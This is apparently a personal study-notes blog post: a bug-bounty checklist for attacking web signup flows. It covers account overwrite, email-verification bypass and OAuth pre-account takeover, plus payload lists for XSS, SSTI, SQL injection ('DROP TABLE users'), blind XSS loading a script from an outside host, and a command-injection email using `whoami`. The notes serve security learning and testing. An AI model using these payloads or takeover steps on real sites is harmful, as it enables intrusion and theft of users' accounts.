---
title: "My First Post"
date: 2026-12-24 16:00:00 +0200
categories: [Study Notes]
tags: [cybersecurity]
---

## Why I'm back
Write your post here.


---

---

- [ ]  **Sign up and receive an email with a focus on reflection.**

---

## **Duplicate registration / Overwrite existing user.**

> 
> 
> 1. **Create first account in application with email say abc@gmail.com and password.**
> 2. **Logout of the account and create another account with same email and different password.**
> 3. **You can even try to change email case in some case like from abc@gmail.com to Abc@gmail.com**
> 4. **Finish the creation process — and see that it succeeds**
> 5. **Now go back and try to login with email and the new password. You are successfully logged in.**

- [ ]  **Try to sign with existing email add    →  The Authorization token may reflect in the response.**
- [ ]  **Try to make two account be same credentials**

> **Try to register using existing email by adding \n at the end, it could sign you into someone's account/overwrite his account.
Example: {"email":"eman@example.com"} ↓ {"email":"eman@example.com\n"}**
> 

- [ ]  **Try with some modify in email**
    
    > **UPPSERCASE
    +1@
    Adding special characters in the email name (%00, %09, %20)
    Put black characters after the email: `test@test.com a`
    victim@gmail.com@attacker.com
    victim@attacker.com@gmail.com**
    > 

> Try to signup two account with the same email → let’s say omar@gmail.com & om.ar@gmail.com
and Try to rest password in one and check the inbox in anther 
Try to change password and login to both with new password 
Try to change email
reference → 
https://medium.com/@tushar.tilak.sharma/p5-to-p1-intresting-account-takeover-6e59b879494b
> 

---

## **DOS at Name/Password field in Signup Page.**

> 
> 
> 1. **Go Sign up form.**
> 2. **Fill the form and enter a long string in password (100000)**
> 3. **Click on enter and you’ll get 500 Internal Server error if it is vulnerabl**
- [ ]  **Try To Insert Large String 50.000+ Characters OR Numbers in POST Parameters To Cause Errors Exposing Sensitive Information**

---

- [ ]  **No Rate Limit at Signup Page ????**

---

## Try to bypass email verfications

> Try to brows directily to the file which come after verication the email
> 

> Response or Status Code Manipulation. (Replacing the bad responstatus like 403 to 200 can be useful)
 changed the status from "False" to "True" → {"status":false to "status":true}
> 

> Try to enter not correct code and catch the request and chang the parameter which determinde that
> 

> Create 2 accounts in 2 different browsers
You will get a verification link in the mailbox
paste the verification link of the 1st account in the 2nd browser (where the 2nd account is created).
You will see that your email is verified
> 

> signup an account and verfy it and log into 
change your email to controlled email
Don’t use the verification link 
change your email to uncontrolled email 
now use the link from first account to verfication
booooooooooom
> 

### Try bypass the email verification by changing the email

> **create new accont by email a
don’t vervy your email and chang it to email b
the verfication linke will send to b
verficate the email
rechang the eamil to a**
> 

> 
> 
> 
> **1) First You need to Create an account with Your Own Email Address.
> 2) After Creating An Account A Verification Link will be sent to your account.
> 3) Dont Use The Email Verification link. Change Your Email to Victim's Email.
> 4) Now Go in Your Email and Click on Your Own Email Verification Link.
> 5) if the Victim's Email Get Verified then This is a Bug.**
> 

> 
> 
> 1. **Sing up on the web application as attacker@mail.com**
> 2. **You will receive a confirmation email on attacker@mail.com, do not open that link now.**
> 3. **The application may ask for confirming your email, check if it allows navigating to account settings page.**
> 4. **On settings page check if you can change the email.**
> 5. **If allowed, change the email to victim@mail.com.**
> 6. **Now you will be asked to confirm victim@mail.com by opening the confirmation link received on victim@mail.com, insted of opening the new link go to attacker@mail.com inbox and open the previous received link.**
> 7. **If the application verifies vitim@mail.com by using perivious verification link received on attacker mail, then this is a email verification bypass.**

---

---

## **Path Overwrite**

> **If an application allows users to check their profile with direct path /{username} always try to signup with system reserved file names, such as index.php, signup.php, login.php, etc. In some cases what happens here is, when you signup with username: `index.php`, now upon visiting target.tld/index.php, your profile will comeup and occupy the index.php page of an application. Similarly, if an attacker is able to signup with username `login.php`, Imagine login page getting takeovered.**
> 

---

## Try to sign up with company email address → to get **Authorities OR Get More Functionalities**

- After sign up **Try To Access To All Endpoints Of The Company Without Verifying admin@company.com.**

> @company.com
@company.com+space
@company.com → As Capitalize
> 
> 
> **admin@gmail.com@company.com**
> 
> **me+(@gmail.com)@company.com**
> 
> **"me@gmail.com"@company.com**
> 
> **"<me@gmail.com>"@company.com**
> 
> **"me@gmail.com;"@company.com**
> 
> **"me@gmail.com+"@company.com**
> 
> **admin@googlemail.com@company.com**
> 
> **me+(@googlemail.com)@company.com**
> 
> **"me@googlemail.com"@company.com**
> 
> **"<me@googlemail.com.com>"@company.com**
> 
> **"me@googlemail.com;"@company.com**
> 
> **"me@googlemail.com+"@company.com**
> 
> **admin@COMPANY.COM**
> 
> **'admin@company.com '**
> 
> **admin@company.com**
> 

- [ ]  **If Company Accepted admin@company.com As Email Address But You Can't Activate It , Try To Spoof Host Header e.g X-Forwarded-Host OR X-Host**
    - **X-Forwarded-Host: me.com**

---

## Try to sign up with

- list of payloads as Email to get XSS SSTI SQLI or Abusing of Databas
    
    > **me+(<script>alert(0)</script>)@gmail.com**
    > 
    > 
    > **me(<script>alert(0)</script>)@gmail.com**
    > 
    > **me@gmail(<script>alert(0)</script>).com**
    > 
    > **"<script>alert(0)</script>"@gmail.com**
    > 
    > **"<%= 7 * 7 %>"@gmail.com**
    > 
    > **me+(${{7*7}})@gmail.com**
    > 
    > **"' OR 1=1 -- '"@gmail.com**
    > 
    > **"me); DROP TABLE users;--"@gmail.com**
    > 
    > **%@gmail.com**
    > 
- in user user name , last name , first name
    
    > **{{7*7}} , {7*7} OR ${7*7}
    <%
    <%= 7 * 7 %>
    "><script src=//me.xss.ht></script> → blind xss In Admin Panel.
    <img src="//me.xss.ht"> → blind xss In Admin Panel.
    TRUE , NULL UNDEFINED**
    > 
- [ ]  Try blind xss in password if it reflect plain text in backend.
- [ ]  **Try To Insert Blind XSS In User-Agent**
- [ ]  **Try To Inject Blind XSS e.g. "><script src=//me.xss.ht></script>In X-Forwarded-For Header**
- [ ]  **Try To Insert Invisible Range %00 To %FF in Your Email OR Username e.g. Victim's Username is bob , You Can't Register it So Use bob%00 OR %01bob**
- [ ]  **HTML injection in username, etc. In the First Name parameter, an HTML Injection payload (<a href="attacker.com"><h1>Please click here to login to your account<h1></a>)**
- [ ]  **create account with the first name `http://attacker.com/` and last name .**

---

## Try to sign up with **List With Burp Collaborator Mail Address**

> 
> 
> 
> **me@id.collaborator.net**
> 
> **me@[id.collaborator.net]**
> 
> **user(;me@id.collaborator.net)@gmail.com**
> 
> **me@id.collaborator.net(@gmail.com)**
> 
> **me+(@gmail.com)@id.collaborator.net**
> 
> **me@id.collaborator.netuser@gmail.com**
> 
- **Sometimes They Ping Your Host Before Sending A Mail So Try To Sign Up By Using Burp Collaborator Mail Address with Injection OS Command To Get RCE email=me@`whoami`.id.collaborator.ne**

---

- [ ]  **Try To Set Your Birthday Today OR Tomorrow To Test Functionality Of Buying Giftcards With Birthday Discounts**

---

- [ ]  **Retrieve Data From Deleted Account , By Signing Up With the Old-Email Address That Was Associated To it**

---

- [ ]  **Check the rules of the password quality by sign up many emails with predicted weak passwords or from change the email**

---

## Sign up with X

> **signup an account with an eamil 
and signup with anther way (google,facebook,githup) that is belong to the same email.**
> 
- [ ]  **Try hos header poisioning → may it chang the redirection place**

> **try to signup with githup account wich not verticated the email.**
> 
> 
> **Try registering an account again, but this time with a different method, such as ‘sign up with Google’ from same email address.**
> 
> **Due to the fact that both email addresses are the same, the web application will link the two accounts.**
> 
> **Now try logging in using the specified password and username. Check to see whether you can see information from that account that was retrieved via Google.**
> 

> **1-sign up with google account and logout
2-Try sign up with same email
3-Now it will may be link you with exist accout so you will have account take over**
> 

> **If the application does not require email verification on account creation, try creating an account with a victim’s email address and attacker password before the victim has registered.
 If the victim then tries to register or sign in with a third party, such as Google, it’s possible the application will do a lookup, see that email is already registered, then link their Google account to the attacker created account.
 This is a “pre account takeover” where an attacker will have access to the victim’s account if they created it prior to the victim registering.**
> 

### Are you working on a target site that supports "Login with Facebook"?

> **Disable email sharing during Facebook login and be ready for unusual design flows that could enable you to take over other users' accounts.
      1️⃣  Log in with Facebook on any app.**
> 
> 
>       **2️⃣ Click "Edit Access."** 
> 
>       **3️⃣ Uncheck the email address checkbox.**
> 
>       **4️⃣ Click Continue.**
> 
> **Account Takeover via Linking Facebook Flow:
>       1️⃣ Went to http://example[.]com, used "Login with Facebook" (Uncheck share email on Facebook).**
> 
>       **2️⃣ The target site asked to enter an email to link my FB account as no email was shared from FB. Entered victim@example.com, a confirmation link was sent to the victim's email to bind the account.**
> 
>       **3️⃣ Repeated the same steps on the target site using the same FB account, this time choose to link attacker@example.com on target site – received the same link as step (2) on the attacker controlled email!**
> 
>       **4️⃣ Knowing this, repeated the same steps again to link victim@example.com, and used earlier link which was received on attacker@example.com to takeover victim@example.com account.**
> 
> **Direct Account Takeover via Login with Facebook:**
> 
>       **1️⃣ Went to http://example[.]com, used "Login with Facebook" (Uncheck share email on Facebook).**
> 
>       **2️⃣ The target site prompted me to enter an email to link the FB account to an existing account since no email was shared from FB. Entered victim@example.com. It directly logged me into victim@example.com without                             any further verification, leading to a complete account takeover.**
> 
- [ ]  **Pre account take over**
    
    > **Create an account with unregistered victim’s email
    After sometime victim going to signup using google OAuth method
    if you can login to the same account with the two methodes → vuln**
    > 
    > 
    > **→ Suppose attacker create an account using victim email address and don’t verify it.
    > Now after sometime victim want to login Into target.com using Oauth function.
    > Now victim can easily loged in into account.
    > What happens here, attacker can also login into victim account using email and password, because he created victim account and can takeover the account.**
    > 

---

- [ ]  **Try to sign up with email(attacker@gmail.com) Before confirmation it …. Chang the email  from chang email fun to victim email Booom the app make me get victim account.**

---

- [ ]  **Try to make username enumeration via verify the account**

---

- **Try To add name Of parameter[ ] In Email OR Password Parameter To Over Write Value Of The Parameter**
    - **email[ ]=me@gmail.com&email[ ]=victim@gmail.com&**
    - **pass=********&captcha=Random**

---

- [ ]  **Signup with any email and enable 2FA without verifying email**

---

- [ ]  **Try to sign up with victim email and change the email or add anther email or enable 2FA on your controlled email → that make victim can’t  take an account**

---
